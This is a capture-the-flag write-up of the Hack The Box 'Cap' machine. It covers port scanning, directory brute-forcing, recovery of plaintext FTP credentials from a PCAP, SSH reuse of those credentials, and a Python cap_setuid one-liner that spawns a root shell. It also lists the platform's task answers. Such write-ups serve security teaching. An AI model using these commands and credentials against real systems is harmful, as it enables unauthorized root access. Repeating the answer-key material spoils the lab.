# HackTheBox - Cap | PCAP Analysis & Linux Privilege Escalation
![](images/11.png)
## Machine Overview

**Cap** is an Easy-level Linux machine on Hack The Box. The challenge focuses on web enumeration, network traffic inspection, credential discovery, and Linux privilege escalation.

The machine hosts a web-based security monitoring dashboard that provides access to captured network traffic. By inspecting one of the available PCAP files in Wireshark, we can recover credentials transmitted without encryption.

Those credentials provide access to the machine through SSH. After gaining a foothold as `nathan`, further enumeration reveals an interesting Linux capability assigned to Python. Abusing this capability allows us to escalate privileges and obtain root access.

**Topics covered:**
- Web Application Enumeration
- Nmap Scanning
- PCAP Investigation with Wireshark
- Credential Extraction
- Linux Capabilities
- Privilege Escalation

---

## 1. Reconnaissance & Port Scanning

I started by checking all TCP ports to identify the services exposed by the target.

```bash
iamwhoiam@iamwhoiam:~$ nmap -p- -sV -sC -v -oA enum --min-rate 4500 --max-rtt-timeout 1500ms --open TARGET_IP
```

The scan identified three accessible services:

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 8.2p1 |
| 80 | HTTP | Gunicorn |

The HTTP service looked interesting, so I decided to investigate the web application before attempting to access the other services.

## 2. Web Application Enumeration

Opening the target's web service in a browser reveals a security monitoring dashboard.



The application provides information about network activity, including failed authentication attempts and suspicious connections.

While exploring the navigation panel, I noticed an option for viewing captured network traffic. This appeared to be a promising place to investigate for potentially exposed information.



The dashboard displays packet capture information that can be downloaded and examined locally.

## 3. Discovering PCAP Files

To identify the available resources under the `/data/` endpoint, I used Gobuster.

```bash
iamwhoiam@iamwhoiam:~$ gobuster dir -u http://TARGET_IP/data/ -t 30 -w /usr/share/wordlists/dirb/common.txt -b 302,403,404
```

**Interesting results:**

```text
/0    (Status: 200)
/00   (Status: 200)
/01   (Status: 200)
/02   (Status: 200)
/03   (Status: 200)
/1    (Status: 200)
/2    (Status: 200)
/3    (Status: 200)
```

These results indicate that multiple resources are accessible through the `/data/` endpoint.

I decided to download one of the available captures and inspect its contents using Wireshark.

## 4. PCAP Analysis & Credential Discovery



After downloading the capture file, I opened it in Wireshark to examine the communication between the systems.



During packet inspection, I found FTP authentication information transmitted in plaintext.

**Recovered credentials:**

| Field | Value |
|---|---|
| Username | `nathan` |
| Password | `Buck3tH4TF0RM3!` |

This is an important finding because the same credentials may have been reused for another service.

Since SSH is also available, I tried authenticating with the recovered username and password.

## 5. Initial Access - SSH

```bash
iamwhoiam@iamwhoiam:~$ ssh nathan@TARGET_IP
```

The login was successful. I now had access to the target as `nathan`.

First, I verified the current account:

```bash
nathan@cap:~$ id
uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)
```

Next, I retrieved the user flag:

```bash
nathan@cap:~$ cat user.txt

```

<badge color="success">User flag obtained</badge>

## 6. Privilege Escalation - Linux Capabilities

With initial access established, the next objective was to identify a way to gain elevated privileges.

I used LinPEAS to inspect the system for potentially exploitable configurations.

One particularly interesting result was:

```text
Files with capabilities (limited to 50):

/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

The Python 3.8 executable has the `cap_setuid` capability assigned to it.

Normally, changing a process's UID to root requires sufficient privileges. However, this capability allows the Python process to change its user ID.

This provides a possible privilege escalation path.

I checked the Python capabilities technique documented on GTFOBins:

https://gtfobins.github.io/gtfobins/python/#capabilities

### Exploiting cap_setuid

I executed the following command to change the process UID to `0` and spawn a Bash shell:

```bash
nathan@cap:~$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

The command successfully spawned a shell with root privileges.

To confirm the privilege level:

```bash
root@cap:~# whoami && id
root
uid=0(root) gid=1001(nathan) groups=1001(nathan)
```

The UID is now `0`, confirming that the privilege escalation worked. The primary group remains `nathan`, which does not prevent us from accessing the root-owned files in this scenario.

Finally, I retrieved the root flag:

```bash
root@cap:~# cat /root/root.txt
```

<badge color="success">Root flag obtained</badge>

---

Task 1

Hint
How many TCP ports are open?

3

Submit Task
Task 2

Hint
After running a "Security Snapshot", the browser is redirected to a path of the format /[something]/[id], where [id] represents the id number of the scan. What is the [something]?

data

Submit Task
Task 3

Hint
Are you able to get to other users' scans?

yes

Submit Task
Task 4

Hint
What is the ID of the PCAP file that contains sensative data?

0

Submit Task
Task 5

Hint
Which application layer protocol in the pcap file can the sensetive data be found in?

ftp

Submit Task
Task 6

Hint
We've managed to collect nathan's FTP password. On what other service does this password work?

ssh

Submit Task
Submit User Flag
Submit the flag located in the nathan user's home directory.

User flag owned

Submit Flag

Submit Rating
Task 8

Hint
What is the full path to the binary on this machine has special capabilities that can be abused to obtain root privileges?

/usr/bin/python3.8

Submit Task
Submit Root Flag
Submit the flag located in root's home directory.

Root flag owned



![](images/21.png)
## 7. Final Summary

The Cap machine demonstrated how seemingly harmless network monitoring data can expose sensitive authentication information.

The attack path was:

1. Identified FTP, SSH, and HTTP services using Nmap.
2. Explored the Gunicorn security dashboard.
3. Enumerated the `/data/` endpoint using Gobuster.
4. Downloaded and inspected a PCAP file with Wireshark.
5. Recovered FTP credentials from unencrypted network traffic.
6. Reused the credentials to obtain SSH access as `nathan`.
7. Identified the `cap_setuid` capability on Python using LinPEAS.
8. Abused the capability to obtain root privileges.

**Key Takeaways**

- Unencrypted protocols can expose sensitive credentials.
- Password reuse can turn a single credential leak into broader system access.
- Linux capabilities should be configured carefully.
- A binary with `cap_setuid` can potentially provide a privilege escalation opportunity.

**Machine:** Cap  
**Platform:** Hack The Box  
**Difficulty:** Easy  
**Operating System:** Linux  
**Initial User:** nathan  
**Final Privilege:** root  
**Main Vulnerability:** Exposed credentials and misconfigured Linux capabilities
